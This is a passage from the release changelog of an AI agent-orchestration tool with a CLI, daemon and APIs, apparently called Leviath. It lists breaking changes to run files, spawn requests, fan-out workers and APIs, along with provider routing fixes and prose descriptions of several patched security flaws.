  coded `SPAWN_OUTCOME_UNKNOWN`), since its run may have started anyway. For the old behaviour, set `spawn_timeout_secs` to
  the same value as `request_timeout_secs`.
- **Breaking.** Run files move to binary layout 6: a run's delivery keeps
  the idempotency key it was spawned under, and a graph's and a stage's
  `routing` are recorded, so a run resumed after a daemon restart keeps its
  blueprint's routing instead of taking the operator's `[limits]`. The
  daemon upgrades layout-2 to 5 files at start, saved in the backup first
  and the original kept as `legacy/run.v5.lvr` (or `v2` to `v4`). A layout-4
  or 5 file's steps are copied as they are; an upgraded run holds no key
  and no routing of its own, since no older layout kept either.
- **Breaking, library.** `DeliveryPlan::of` takes the request's
  `Idempotency`, `DeliveryPlan` has an `idempotency` field, `Delivery` an
  `idempotency_key`, `Spawned` a `deduplicated` flag and `DaemonIdentity`
  an `idempotent_spawns` flag.

- **Breaking.** A fan-out stage declares the workers it may hand items to.
  `[graph.stages.mode.fan_out]` names its `stage` and lists
  `workers_available`, each with a `name`, one of `stage`, `blueprint` or
  `query`, and a `use_for` the model chooses by. With several workers, each
  item of a `fan_out` call names its `worker`, and one call may mix them;
  with one, the model names nothing. A name the stage does not declare, an
  `agent` in a fan-out stage, or a worker whose blueprint does not load is
  refused before anything starts, with the stage's workers listed. The
  stage's `fan_out` tool offers only those names. The daemon rewrites an
  installed `agent.toml` still written with `worker = {...}` at start (saved
  in the home's backup first, the old file kept under `legacy/`), and
  `lev blueprint migrate` rewrites one anywhere else. The bundled blueprints
  use the new form. REST `fan_outs` and GraphQL `FanOut` list
  `workers_available`; the run-file state view lists each item's worker.
- **Breaking.** Run files move to binary layout 4: a fan-out in progress
  keeps the worker of each item. The daemon upgrades layout-2 and layout-3
  files at start, saved in the backup first and the original kept as
  `legacy/run.v2.lvr` or `run.v3.lvr`. Each old fan-out becomes one of its
  stage with its one worker.
- **Breaking, library.** `FanOutDef` has `stage` and `workers_available` in
  place of `worker`, and `FanOutDef::with_worker` in place of `same_graph`.
  `WorkItem` and the run file's `WorkItemState` carry their `worker`, and a
  fan-out's running items are `(id, worker, run)`.
  `FanOutSpawner::worker_inputs` returns `Result<Option<_>, String>`, the
  error saying why a blueprint does not load.
  `leviath_legacy_runs::ConvertError::NotLayout2` is `NotOldLayout`.
- **Breaking.** Every run starts from one typed spawn request and is
  recorded in one run file. A `SpawnRequest` names a blueprint and gives it
  typed inputs, or carries a whole run graph of its own; `lev run`, REST,
  GraphQL, ACP (`_leviath/spawn`), the embed API and the `spawn_agent` and
  `fan_out` tools all build one. Every problem with a request comes back at
  once, each with its path (`inputs.items[2].id`), what was expected, what
  arrived and a hint. `lev run --check`, `POST /api/runs/validate` and
  `_leviath/validate_spawn` run the same checks without starting anything.
  A graph that may never finish runs with a warning on every surface.
- **Breaking.** Blueprints are `agent.toml` files. A graph declares typed
  inputs (`[[graph.inputs]]`: text, bool, int, float, choice, list, record,
  file, path, model, blueprint, duration, url) and the regions each one
  fills; `lev run` takes them as `--input name=value` or `--name value`.
  `lev blueprint migrate` converts an `agent.leviath`, leaving out, with a
  note, any key 0.6.4 accepted but never read. `lev validate`, `lev add`,
  `lev pack` and `lev run` handed an `agent.leviath` say how to convert it.
  All 11 bundled blueprints are rewritten. Unknown keys and unknown inputs
  are errors everywhere except the compatibility routes. A fan-out's
  `max_workers = 0` is refused, and leaving it out means no cap (it was 30).
- **Breaking, REST.** Per-run routes move to `/api/runs/{id}/...`, and
  `POST /api/runs` takes a `SpawnRequest`. The 0.6.4 `/api/agents` routes
  stay, marked deprecated, for older Lair builds; their stages route keeps
  0.6.4's status words. Every answer from one carries a `Deprecation`
  header (RFC 9745), and 0.8.0 removes them. New: `POST /api/runs/validate`,
  `GET /api/schema/spawn-request`, `GET /api/blueprints/{name}/inputs`, and
  `/api/runs/{id}/spec`, `/state`, `/deltas` and `/graph`.
- **Breaking, GraphQL.** `spawnRun(request: SpawnRunRequest!)` takes a
  `source`, typed `inputs`, `launch` and `delivery`, and answers the union
  `SpawnRunResult`. `SpawnRunRequest` loses `blueprint`, `task`, `maxDepth`,
  `yolo`, `allowTools`, `skipSeedCommands`, `captureModelInput`, `regions`,
  `metadata` and `callback`; `OutputRequestWrite`, `RegionSeedWrite` and
  `YoloWrite` are gone, and `output` and `attachments` take
  `OutputShapeWrite` and `SpawnAttachmentWrite`. `RegionKind.HASHMAP` is
  `KEYED`. `SpawnAgentArgsOutput` loses `blueprint`, `task`, `seedContext`,
  `outputFormat` and `outputInstructions`, `FanOutItemOutput.context` is
  gone, and `FanOutOutput.maxWorkers` may be null. New: `Run.spec`,
  `Run.state(at:)`, `Run.deltas`, `Run.graph`, `BlueprintOutput.inputs`,
  `InteractionOutput.answerOptions` and `held`, and the `StageStatus`
  values `PAUSED` and `CANCELLED`.
- **Breaking, library and wire.** The control socket's spawn op, the embed
  `SpawnSpec`, the `spawn_agent` and `fan_out` arguments and ACP region
  markers take the new request.
- A run is one file, `run.lvr`: its spec, every change to its state as a
  typed step (model calls, tool calls, questions, context changes,
  transitions), checkpoints of its state and the code it ran. The JSON files
  beside it are gone; blobs, the final answer, stage logs and taint audits
  stay as files the run file names. `lev run show` reads a run's file, and
  the `run_history` tool lets an agent read its own.
- A run and its stages agree on status: the stage a run stops or is held in
  reads as the run does (`cancelled`, `paused`, `active` again on resume, a
  held run `paused`), and a stage a finished run never reached reads
  `skipped`.
- A run whose machine changed since it started (its providers, an MCP
  server's tools, the code it ran, a stage's sandbox kind) is held, saying
  why, and resumes once the machine is put back. Tool grants and the write
  budget survive a restart.
- A restart picks a run up where it stopped. A resumed run sends only what
  is new: no second `agent_spawned`, rename, spend threshold, completion or
  webhook. A call sent again keeps its execution id and is listed once with
  its real outcome, and `requestedBy` names the model call that asked for it.
  A polled provider job (Meshy, Sora, xAI, Veo) is picked back up rather than
  submitted again. A tool approval or taint-gate question that was waiting
  comes back under the same id with no new model call, paused or not, and
  can be answered while the run is paused.
- `lev serve` and the ACP bridge that reconnect to the daemon are sent the
  events they missed while they were away, so a run that finishes during a
  reconnect still posts its webhook. Against an older daemon they fall back
  to a plain subscription.
- A webhook's signing secret is kept in an owner-only store
  (`~/.leviath/secrets/`); a run's file names it (`signed_with`) and never
  holds it, so a run file can be copied, backed up or read by an agent
  safely. A run whose secret is gone is held with an issue saying which file
  to put back, and deleting a run deletes its secret. Converting a 0.6.4 run
  moves its secret into the store and out of the old files kept under the
  run's `legacy/` folder; the backup still holds it, for going back.
- The first start after an upgrade converts the old runs in a short-lived
  child process, so the daemon does not keep the memory converting took; if
  the child stops, the daemon converts the rest. An idle daemon reads its run
  list only when a run's file changed.
- `lev` installed with `cargo install leviath-cli` upgrades a 0.6 home the
  way a release binary does: it converts old runs and migrates
  `agent.leviath` blueprints, at daemon start and with
  `lev blueprint migrate`. The converter, `leviath-legacy-runs`, is
  published alongside `lev` until 1.0, so every build carries it, and the
  `legacy-runs` feature is gone.
- `fan_out` holds each item to the worker's declared inputs as `spawn_agent`
  does: an item missing a required input is refused, with the item's path.
- `lev respond <id> <answer>` takes what the question shows: `allow`,
  `allow-stage`, `allow-run`, `deny`, `yes`, `no`, an option's label or its
  number (options are numbered from 1 everywhere they are listed), or the
  text. The flags stay as aliases, and the API takes each option's id.
  `lev respond` with no id says that `lev interactions` lists them.
- The first start of the daemon on a home an earlier release wrote backs up
  what it changes under `~/.leviath/backups/<version>-<time>/`, never
  deleted, then upgrades the installed `agent.leviath` blueprints and
  converts the old runs, with a progress bar and a summary for whoever is
  waiting. A dropped key is warned about in the summary, `lev list` and
  `lev validate`. A blueprint that cannot be upgraded is named once, then
  only by `lev list`, with the reason. The backup's `README.txt` and
  [the daemon docs](https://leviath.dev/docs/daemon) say how to go back.
- Run one version of `lev` and its daemon at a time, and run
  `lev daemon restart` after upgrading. Each release reads the home its own
  way, and a `lev` of 0.6.4 or earlier talking to this daemon shows an empty
  `lev ps`, no open questions and runs it cannot read; it also replaces any
  daemon of another build when it starts a run. A `lev` of this release says
  on every command that talks to the daemon, and in `lev daemon status`,
  when the daemon is another build, which one is newer, and what to do, and
  replaces only an older daemon. With no daemon running, `lev run` of an
  installed `agent.leviath` starts the daemon, which upgrades it, and runs it.
- `lev validate --json` gives each input a `type` and the `regions` it
  fills, beside 0.6.4's `key`, `region` (the first of them) and `required`,
  and gains `may_never_finish`. `lev stages --json` gains `computed_calls`
  and `reported_calls`.
- A blueprint named like a `lev run` subcommand (`show`, `help`) runs with
  an option first, `lev run --task "..." show`, and `lev add` prints that
  form for it.
- **Breaking.** `lev respond` only answers. It takes a `REQUEST_ID` and
  exactly one of a `VALUE`, `--choice`, `--approve` or `--deny`, and refuses
  otherwise. It used to answer with an empty string when no value was given,
  which a run reads as nobody answering: a checkpoint approved, a review was
  "acknowledged". Bare `lev respond` no longer lists; `lev interactions` does.
- **Breaking.** A message to a run that has finished is refused: `lev msg`
  exits 1 and says the run reads no more messages, so start a new run.
  0.6.4 printed "message delivered" and exited 0, though nothing would ever
  read the message. `POST /api/runs/{id}/message` answers that refusal 409,
  one to a run held off the machine 409, and one to no run at all 404 as
  0.6.4 did; GraphQL's `sendMessage` answers `CONFLICT`, `RUN_HELD` and
  `NOT_FOUND`.
- GraphQL's `answerInteraction` on an id no run on this machine asked is an
  error coded `NOT_FOUND`, the miss REST answers 404 to. 0.6.4 answered it
  `ALREADY_SETTLED`, which said somebody had answered it. A question that was
  answered or expired is still `ALREADY_SETTLED`. `sendMessage` with
  attachments to a run with no record is `NOT_FOUND` rather than `INTERNAL`.
- `GET /api/update` (and `lev update --check --json`) keeps `renamed_keys`,
  now always empty: an `agent.toml` refuses a key it does not know, so a
  blueprint has no old spellings to rewrite.
- New `lev interactions [REQUEST_ID] [--json]` lists the questions runs are
  waiting on, or shows one in full with the line that answers it, and never
  answers anything. `lev ps` points at it.
- The daemon checks every answer against its question, whoever sends it. An
  answer with nothing in it, text for a tool approval or a confirm, a choice
  past the last option, or feedback beside a grant is refused with the
  reason, and the question stays open. REST answers `400`, GraphQL
  `BAD_USER_INPUT`. An empty text answer is still an answer.
- A message with no text and no files is refused (`lev msg`, REST, GraphQL),
  and so is a blank task for a blueprint that takes one when nothing else was
  handed in.
- A prompt that fills the model's context window ends the stage at once with a
  "Token limit exceeded" error that names the prompt, the window and
  `[model_capabilities]`. It used to go out with a one-token reply budget, be
  nudged and resent about ten times, and end as "never called submit_output".
- Library: `InteractionHub::try_answer` and `AgentWorld::try_answer` say why
  an answer did not land (`AnswerError`), and `InteractionHub::cancel` is
  public.
- The defaults and bundled blueprints use the Claude 5.5 models. The eight
  bundled blueprints that named Claude now name `claude-sonnet-5-5` and
  `claude-opus-5-5` (`anthropic/claude-opus-5.5` through OpenRouter), each
  at the tier it had, and their versions moved up. A `compacting` region's
  default summarizer, the model a stage that names none is reported against,
  and the `lev create` template are `claude-sonnet-5-5` (they were
  `claude-sonnet-4-6`). These models take no temperature, so a compaction
  `temperature` is left out of the request, as it already was for Claude 5.
- Muse Spark on Meta's API takes the audio and video types Meta names: MP3
  and WAV audio and MP4 video, by file id or inline. Any other audio or video
  type is no longer sent to it, and Meta's inline limit is read as 50 000 000
  bytes. Through OpenRouter, Muse Spark takes no audio, as OpenRouter's
  catalogue says.
- `lev` always uses mimalloc. The `mimalloc-allocator` feature is gone, so
  `--no-default-features` (now how a build picks its providers) no longer
  switches the allocator as well. Benchmarking against the system allocator
  is the new `system-allocator` feature.
- `leviath-providers` is a workspace dependency without its default
  features, so a crate built on `leviath-runtime` alone carries no vendor
  providers until it asks for them.
- **Breaking, library.** `StoredTokenRefresher::new` takes the credential
  store the grants live in, as `OAuthClient::authorization_header_with`
  does. `Tool` lives in `leviath-core` (still re-exported as
  `leviath_providers::Tool`), so `leviath-tools` no longer depends on
  `leviath-providers`. `leviath-net` gains `sse`, the Server-Sent Events
  framer and split-character decoder (`Utf8Carry`) every event-stream client
  uses, and `same_origin_redirects`. `leviath-core` gains
  `hash::stable_hasher`, for hashes kept across builds, and
  `duration::now_secs_u64`. `AgentInstaller::try_new` reports a missing home
  directory instead of panicking.
- **Library, `leviath-cli`.** `credentials::PROVIDER_KEYS` is no longer
  public; the provider key table lives in `config`. `commands::mcp::McpEnv`
  holds a `credentials::McpGrants` (the grant file and the store its tokens
  are kept in) in place of its `store_path` and `credential_store` fields.
  `commands::update::execute_blocking` runs `lev update` from async code.
- `read_files` answers a directory with its listing, as `read_file` does,
  and a file that is not text with an error naming it.
- `lev providers retention set` and `lev providers retention bedrock` take
  their words in any case and list them in `--help`. `lev pack` and `lev
  rage` print sizes the way the rest of lev does (`240 KB`, `18.2 MB`).
- A stage whose conversation holds calls to tools it does not have is told
  which tools it has and which earlier ones it does not. A model read its
  own earlier calls as proof the tool existed, and one run in six had a call
  refused for it.
- A stage that still owes its final output, or a required region it has not
  written, is warned two replies before its iteration cap. One that reaches
  the cap still owing its output gets one more reply that can only call
  `submit_output`, then the cap ends it as before.
- A fan-out stage whose worker is a stage of its own graph is told how many
  replies each worker has, from the worker's `max_iterations`, so it can
  size the work items to fit.
- `reviewer` 0.4.1: `diff` is optional, and left out, the review covers the
  code in the working directory. A worker keeps the files it reads in
  `findings`, so the conversation window no longer evicts them and it does
  not read them twice.

### Fixed

- `Region::upsert_by_key` keeps a keyed region inside its budget when it
  replaces a key with something larger, by evicting the least recently
  written other keys. A write too big for the region now fails before
  anything is evicted, where a new key used to empty the region first and
  then fail.
- `Region::add_keyed_entry` keeps to a keyed region's `max_entries`. A full
  region lets its least recently written entry go, or refuses under
  `admission = "reject"`. It used to grow past the cap.
- A keyed region evicts the entry written least recently even when several
  were written in the same second. Recency was a whole-second timestamp, so
  ties fell to whichever entry came first in the region.
- `describe_in_prompt` shows a `keyed`, `temporary`, `clearable` or
  `compacting` region's `description` to the model, on the line under the
  region's `[name]:` heading. It only worked for `pinned`, `compact_history`
  and `checklist` regions. A region without the flag renders exactly as
  before; to keep a region's old prompt, drop the flag.
- `GET /api/providers` no longer reports a browser sign-in as both signed in
  and still waiting. The grant was stored a moment before the waiting entry
  was cleared, and a poll that landed in between saw both. The two now change
  together, so each poll shows the sign-in either waiting or finished. The
  waiting entry is also recorded before the browser opens, so a sign-in that
  finishes very quickly cannot leave it behind for good.
- Two runs that each declare an MCP server under the same name, but with a
  different command, arguments, environment, URL or headers, each reach
  their own server. The daemon shared one connection per server name, so
  the second run to start took the name over. When either run's server went
  idle or exited, the other run lost its tools. A connection is now kept
  per launch spec. Runs declaring the identical server still share one, and
  it stays up while any of them is live. Tool names stay
  `<server>__<tool>`.
- A gateway's relayed upstream failure no longer ends the stage. OpenRouter
  relaying Meta's `model_not_found` for a model it lists, during a short
  outage, was read as a model that does not exist, so fan-out workers on a
  bare `muse-spark-1.3` died at random. A relayed 404, 408 or 5xx, and a 404
  for a model the provider's own listing names, now count as
  `model-unavailable`: retried on the same provider with backoff, then moved
  to the next route. They are not counted against the provider's circuit
  breaker.
- A bare model name that a provider answers with a real 404 moves to the
  next provider in `provider_order` serving that model, in the same turn,
  with a WARN naming both. A pinned `provider/model` keeps its answer.
- A bare model name goes to a provider that lists it. Google claimed any id
  with `-image` or `-tts` in it, so a bare `muse-image-1.0` ran on Google
  first, which does not serve it, when Google came before Meta in
  `provider_order`. OpenAI likewise claimed `muse-voice-transcribe-1.0` and
  Google's speech models. Providers now answer from their model list, the
  models built in and the models you configured. A provider that only
  recognises its own family by name (`gemini-*`, `claude-*`, `gpt-*`) is
  passed over for a model another provider in the order lists. Bedrock
  claims every model in its own built-in list, including Kimi
  (`moonshot.kimi-k2-thinking`), which it did not.
- `GET /api/runs/{id}/tree-status` no longer crashes `lev serve` on a run
  record that names its own descendant as its parent. The walk recursed
  until the stack ran out and aborted the whole server; GraphQL
  `treeStatus` on the same record never answered. Each run is now walked
  once.

- A layout whose budgets are all fixed numbers and whose
  `total_budget_tokens` is `0` now runs on the model's context window, the
  way a layout with percentage budgets does and the way `lev test` already
  did. It ran on a window of zero tokens: every stage after the first failed
  on entry with `stage system prompt ... does not fit context region
  'stage_instructions': ... > 0`, the entry stage ran without its
  instructions, and every request asked the model for a one-token reply.
  Such a run's oldest entries are now evicted as it nears the model's
  window, like any other run's. A nonzero `total_budget_tokens` is
  unchanged.

- A `seed` on a region only a stage's own `layout` or `add` declares now
  reaches the model. The seed ran at spawn, but the window it was written
  into held only the shared layout's regions, so the stage's region came
  out empty. Its seed now lands the first time a stage that declares it is
  entered, including the entry stage, a stage entered after a daemon
  restart, and a fan-out worker's stage. It lands once per run, like a
  seed in the shared layout. A `refresh = "each_stage"` tool seed on such a
  region also refreshes on entry to its stage.
- A shell command a run started no longer keeps running after the daemon
  is killed (`kill -9`, a crash). It could go on changing files after the
  run had moved on, and a model that re-ran it got two copies. The command
  is now tied to the daemon: a job object on Windows, and on macOS and
  Linux a watchdog that kills its process group when the daemon's pipe to
  it closes. The daemon also records each running command under
  `~/.leviath/running/`, and a daemon starting after a crash stops any
  command left there before it reloads runs, checking the process's start
  time so a reused pid is never killed. On Windows a shell command's own
  child processes now end with it on a timeout or a cancel too, where only
  `cmd.exe` was stopped before.
- A text file (`text/markdown`, JSON, an `.obj` mesh) in a stage's context
  reaches the model as its text, whatever the model's input types name. A
  model that declares `text/*`, Muse Spark among them, was sent the file
  natively: its stand-in where the request has no block for it, or an
  `input_file` that Meta refused with 400 "Invalid upload request". A part
  that asks for `deliver = "native"` gets its text too, since no request
  shape has a native block for one.
- An image from Muse Image, xAI or OpenAI is typed by its bytes, not by the
  format the reply names. Meta names `output_format: "webp"` on every reply,
  and an edit that returned a PNG was stored as a WebP, so a stage declaring
  an `image/png` artifact failed.
- Muse Image is sent the stage's `output_format` (`png`, `jpeg` or `webp`),
  `reasoning_strength` and `moderation`. They were never sent, so every image
  came back in Meta's default WebP.
- An image, video or audio stage that made the wrong type for its declared
  artifact now fails at once, naming the type it made and the one it
  declared. It used to be nudged to call `submit_output`, and the nudge was
  the next prompt its model was sent: three more paid generations of the same
  type before the run gave up. To accept any image, declare the artifact as
  `image/*`.
- A Veo, Sora or Grok Imagine video length written `"4s"` or `"4"` is four
  seconds. It was read as unset, and the vendor made its default length,
  eight seconds on Veo, at twice the cost. A length that is not a whole
  number of seconds, a Veo `resolution` other than `720p`, `1080p` or `4k`, a
  Veo `aspect_ratio` other than `16:9` or `9:16`, and a Sora `size` that is
  not `WIDTHxHEIGHT` now fail the stage before anything is sent, naming the
  parameter and what it takes, where they used to be dropped or passed on.
- A `fan_out` call whose `items` is a string holding a JSON array is read as
  that array. It was refused with "`items` must be an array".
- `lev models show` reports the input and output types the provider sends a
  listed model, the same ones `lev models list --accepts` and `--produces`
  filter on. It printed `text/*` both ways for `muse-image-1.0`, which `list
  --produces image/*` lists.
- Deleting a run's uploads at Meta no longer logs a warning per file. Meta
  answers `DELETE /v1/files/{id}` with 501 Not Implemented, so its uploads
  stay until the expiry they were uploaded with; the 501 is logged at debug
  level.
- The title call no longer fails on an OpenRouter model that always reasons,
  such as `meta/muse-spark-1.3`. It asked every OpenRouter model to turn
  reasoning off, which Muse Spark refuses with a 400 ("Reasoning is
  mandatory"), so the run fell back to another provider or got no title. A
  model whose catalogue entry says reasoning is mandatory, or a `meta/` model
  the catalogue does not describe, is asked for its lowest effort instead
  (`low` when it takes it). A refusal of that kind is asked again once at the
  lowest effort, and the model is remembered until the daemon restarts.
- `mode = "interactive"` did nothing: the stage moved on after its first
  reply like an autonomous one. It now waits for the next message, as the
  docs said.
- `lev agent-client` no longer drops a session's second prompt without a
  word when the run has finished. An interactive blueprint's run takes it
  as its next message.
- A GraphQL `runEvents` subscription filtered only on `metadata`, or on
  anything else a status frame cannot change, no longer misses a run whose
  spawn frame reaches `lev serve` before the run's record does. Such a run is
  asked again on each of its frames, which wait meanwhile, and joins with
  all of them, spawn first.
- `/ws/graphql` now pings every 20 seconds, closes a peer that has not
  answered for 60, and gives each frame 10 seconds to go out, the same
  keepalive `/ws` has. A peer that stopped reading no longer holds its
  subscriptions and their buffers until TCP gives up. A peer that stops
  answering on `/ws` or `/ws/graphql` is now dropped when its pong is due,
  60 seconds after the unanswered ping, rather than at the next ping after
  that.
- Multi-stage runs on Meta's Muse Spark (directly or as OpenRouter's
  `meta/*`) no longer loop between a finished stage and its error recovery
  until the revisit cap. The routing request sent `tool_choice: "none"`, which
  Meta refuses with a 400 because it takes only `"auto"`. Routing requests to
  Meta, to `meta/*` on OpenRouter, and to any OpenRouter model whose catalogue
  entry does not list `tool_choice`, now go out with no tools instead. A
  routing request whose `tool_choice` any provider refuses with a 400 is asked
  again once without tools, and that provider and model skip the `tool_choice`
  for the rest of the process.
- On a model that always reasons, the "which stage next?" answer no longer
  comes back as the model's working-out. The routing call capped the reply at
  256 tokens and sent no reasoning control, so Muse Spark spent the budget
  thinking, and OpenRouter handed back the reasoning as the answer. The cap is
  now 2,048 tokens. Routing calls to Meta, Codex, xAI and Grok ask for `low`
  reasoning effort, and an OpenRouter model that must reason gets the least
  effort it takes, by the title call's rule. Anthropic's models get none on
  any route, so the routing call keeps the stage's cached context. A reply
  cut off by the cap, or one whose text is the model's reasoning, is read as
  naming no stage.
- `lev serve` reads `config.toml` before it starts a daemon, so a broken
  config is named in the error. With no daemon running it was reported as a
  daemon that did not start within 5 seconds.
- Daemon builds compare versions the way semver does: `0.7.0-beta.1` is
  older than `0.7.0`, so a release replaces a beta daemon instead of
  deferring to it.
- A graph's compaction model is resolved the way a stage's model is
  (#967). An entry with no provider is an open route that `provider_order`
  and `default_provider` answer, `override_model` and the fallbacks apply,
  and `models = [...]` lists several with failover. Before, a bare name never
  summarized anything, and a named provider sent the run's context there even
  when the user preferred another. `compaction` with no model runs each
  summary on the current stage's model. Memory-pressure, edge and child
  content summaries all walk the resolved routes, moving on when a provider
  turns out to be unusable, and `lev validate` prints the compaction model a
  run would use.
- A spawn over `lev serve` no longer answers 408 at the 30 s request
  deadline while the daemon goes on to start its run. A graph with MCP
  servers or command seeds can take minutes to start, and a client that
  retried after the 408 started the run twice. Spawns now run under their
  own deadline, and a key makes a retry safe.
- A fan-out stage runs only the worker its blueprint declares. A reviewer
  run's `fan_out` call named `"agent": "review"`, which replaced the stage's
  `review_worker`, and ten workers were queued for a blueprint that does not
  exist: each failed to start, and the run went on without them. Such a call
  is now refused, and a worker blueprint that does not load refuses the call
  before any worker is queued.
- The bundled reviewer's summary no longer asks for "the report file you
  wrote": no stage of it can write a file.
- **Security.** A signed `fileUrl` opens only the file it was minted for. The
  signature covered the route and not its query, so a link to one file with
  its `path=` edited opened any other file in the run's working directory.
  Every parameter but `download` is now signed.
- **Security.** The byte routes (`files/raw`, `blobs`, `artifacts`,
  `exports`) answer with `X-Content-Type-Options: nosniff`, and every type
  but PDF with `Content-Security-Policy: sandbox`, so an HTML file an agent
  wrote cannot run script as a page of the API's origin.
- **Security.** Webhook deliveries and a script's `http_*` calls check the
  address they connect to, not only the one the URL resolved to when it was
  checked. A name that answered publicly and then privately (DNS rebinding)
  is refused. The proxies the machine is set to use are exempt.
  `leviath_net::CheckedResolver` is the resolver, for any client of URLs an
  agent chose.
- **Security.** rustls is 0.23.46, past RUSTSEC-2026-0346 (a session
  value's `Debug` printed its TLS secret) and RUSTSEC-2026-0347 (data
  buffered before a rejected Encrypted Client Hello went to the outer
  server).
- **Security.** rustls-webpki is 0.103.16, past RUSTSEC-2026-0382: a
  certificate chain through one of the distrusted emSign intermediates, whose
  private keys are now public, could pass verification.
- **Security.** The outbound policy also refuses all of `0.0.0.0/8`, IPv6
  documentation (`2001:db8::/32`) and local-use NAT64 (`64:ff9b:1::/48`). An
  IPv6 address that carries an IPv4 one, as IPv4-compatible (`::a.b.c.d`),
  NAT64 (`64:ff9b::/96`) or 6to4 (`2002::/16`), is judged by the IPv4 one.
- A `shell` call that starts something in the background (`sleep 30 &`)
  returns when its shell exits, with a note that the job was stopped. The
  job held the shell's output open, so the call waited for its 60 s
  timeout. A call that does time out names its real limit and keeps what the
  command wrote before it was stopped.
- `write_file` and `edit_file` replace a file that is there in one step,
  keeping its permissions, so a run stopped mid-write leaves the old file
  whole. `edit_file` refuses an empty `old_str` with a message saying what
  to send instead.
- On macOS and Linux, `write_file` and `read_file` on `nul` use `/dev/null`.
  The path was handed back as it was, relative, so a write made a file
  named `nul` in the directory the daemon was started in.
- `lev mcp login` (and the dashboard's and `lev serve`'s login) and the
  daemon's MCP token refresh no longer overwrite each other's tokens. Each
  loaded the whole token store early and saved it back late, so a refresh
  could undo a login made meanwhile, or a login could put back a rotated
  refresh token and log that server out. Each change now lands under a lock
  on the store as it stands. A `mcp-auth.json.lock` file sits beside it.
- `leviath_package::AgentInstaller::uninstall` and `get_installed` refuse a
  name that is not one safe path component, as an install does, rather than
  removing or reading the directory `..` names. An install sweeps staging
  directories a crashed install left behind once they are an hour old.
- **Breaking, library.** `AgentInstaller::new` and its `Default`, which
  panicked without a home directory, are gone; use `try_new`.
  `McpGrants::save` is `McpGrants::set(server, auth)`, and
  `AuthStore::update_with` is the way to change a store other processes
  write.
- `leviath-alloc` fails to build if `libmimalloc-sys` renumbers the option
  next to the one it sets, its audit note names the mimalloc v3 header it
  builds against, and it carries the crates.io metadata and README the
  other crates do.
- Every dependency version but the allocator's is declared once, in the
  workspace table, and `tower` is a test-only dependency of `leviath-cli`.
  `cargo xtask version --check` names a release workflow it cannot read,
  rather than listing every crate as missing from it. CONTRIBUTING lists
  what the pre-commit hook runs (not the tests) and what a version bump
  does to the changelog.
- `leviath_sys::write_atomic`'s doc says what it does with no mode and no
  file to copy one from: the new file is owner-only (`0o600`) on Unix.
- The shell the `shell` tool runs is worked out once per process, rather
  than leaking a copy of `$SHELL` on every call.
- Signed links percent-encode file and artifact names, so a name with a
  space, `&`, `#`, `+` or `%` links to itself.
- `lev serve --host localhost` and `--host ::1` start. Only an IPv4 address
  was accepted, though the warning for a non-local host named both. A name
  that resolves to both families binds its IPv4 address.
- The bearer scheme is matched in any case (`bearer` works), a WebSocket's
  `?token=` is percent-decoded, and a 401 carries `WWW-Authenticate: Bearer`.
- `/api/fs/dirs` answers 403 for a directory the server may not read or
  write, rather than 404 or 500, and 409 when another request made the same
  name first. On Windows it refuses a device name (`CON`, `nul.txt`) or a
  name ending in a dot or a space.
- A JSON body over `max_upload_bytes` on a route that also takes a form is
  413, as a form is, not 400. A file part sent as a type the registry cannot
  spell is refused with 400 rather than sniffed; `text/plain; charset=utf-8`
  is read as `text/plain`.
- `GET /api/runs/{id}/blobs/{sha256}` on a run whose file will not read is a
  500 naming the run file, as the listing is, not a 404 for a missing run.
- The API docs say that a download streams after the request's slot and
  deadline end, and that a 408 does not undo a spawn the daemon accepted.
- A run file with a damaged step in the middle keeps every step after it.
  Opening the file took any frame that did not check out as a step a crash
  left half written and cut the file there, so one bad frame deleted the
  rest of the run, checkpoints included. Only the last frame can be torn by
  a crash, so only a writer cuts, and only that. A run whose file is damaged
  is listed as failed, naming the byte, and the file is left as it is.
  Reading a run (`run_history`, `lev run show`, the API, a page-in) never
  writes to its file, so it cannot cut a live run's file while the run is
  writing to it.
- No frame of a run file decompresses past 1 GiB, whatever its header
  claims. One whose header gave no size was decompressed with no limit.
- `lev serve` sends a completion webhook it would have lost. It swept for
  owed webhooks once, before subscribing to the daemon, and a first
  subscription starts after the newest event, so a run that finished in
  between sent none; nor did one whose events the stream skipped (a daemon
  that fell behind, or a server away longer than the daemon keeps events),
  or one whose file or signing secret did not read at that moment. It now
  sweeps once the stream opens, whenever the stream skips events, and every
  five minutes, sends at most eight at once, and leaves a webhook whose
  secret did not read owed rather than dropping it. A skip also reaches
  `/ws` and GraphQL subscribers as `events_dropped`.
- A file a request names by path (a REST `parts` entry or `@path`, a GraphQL
  attachment) is read no further than the upload limit, and the files one
  request names are held to that limit between them. Each was read whole
  before its size was checked, and a request could name any number of them.
  A path that is not a regular file is refused, and the `--workdir-root`
  check comes before any file is read, on the compatibility spawn route and
  on GraphQL `spawnRun`.
- `GET /api/runs/{id}/deltas` and GraphQL `Run.deltas` page a run's steps
  by one rule: at most 200 a read, `to` defaulting to 200 steps on from
  `from`. REST read every step by default, and a run with no steps yet was
  a 400 (`from` 1 after `to` 0); it is an empty page. A run's spec is read
  from the front of its file, and its context, stages and stored parts
  from its end, instead of each read walking the whole file, and a walk
  over a run's history decodes no more steps than it reads.
- A run's raw file, stored part or export over 1 MiB is sent from disk a
  block at a time, and a `Range` request reads only the bytes it asks for.
  Each was read whole into memory first, so a one-byte range of a large
  video cost the whole video. The `Content-Type` is decided as before; a
  large file is read through for UTF-8 only when its first bytes and its
  name leave the type open.
- A multipart body with a second `request` field is refused rather than
  read as the last one, a file field named like `partition` or `parts` is
  refused rather than taken as a `part`, and a body cut off mid-file is a
  400 (it was a 413, as if it were too large).
- A raw graph gets only the global tool permissions, safe commands and read
  paths. Its title was the name `[agent_tool_permissions.<name>]`,
  `[agent_safe_commands.<name>]` and `[agent_read_paths.<name>]` were looked
  up under, at spawn, in its seeds and on resume, so a caller who titled a
  graph after an installed blueprint ran it with that blueprint's grants.
- A tool approval prompt names only the commands that still need approving.
  A line that ran `cd`, `cat`, `ls` and one `sed` read `Allow cat x, cd, echo
  +4 more`, with `sed` hidden in the count, and a stage or run grant also
  recorded the commands the safe list already runs.
- A tool call whose arguments are complete but not valid JSON, an unescaped
  quote say, is refused with the parse error and where it is. It was refused
  as cut off by the output limit and the model was told to split it, so it
  split work that had fitted.
- An Anthropic model reached through OpenRouter caches its conversation.
  Assembly puts its cache breakpoint on a tool turn, and OpenRouter requests
  dropped it there, so a stage whose prompt is mostly tool calls and results
  cached nothing: five review workers sent 8M prompt tokens with no cache
  reads at all.
- A stage that hits its iteration cap with a required region still empty
  records it in `required_regions_abandoned`, and the cap note names the
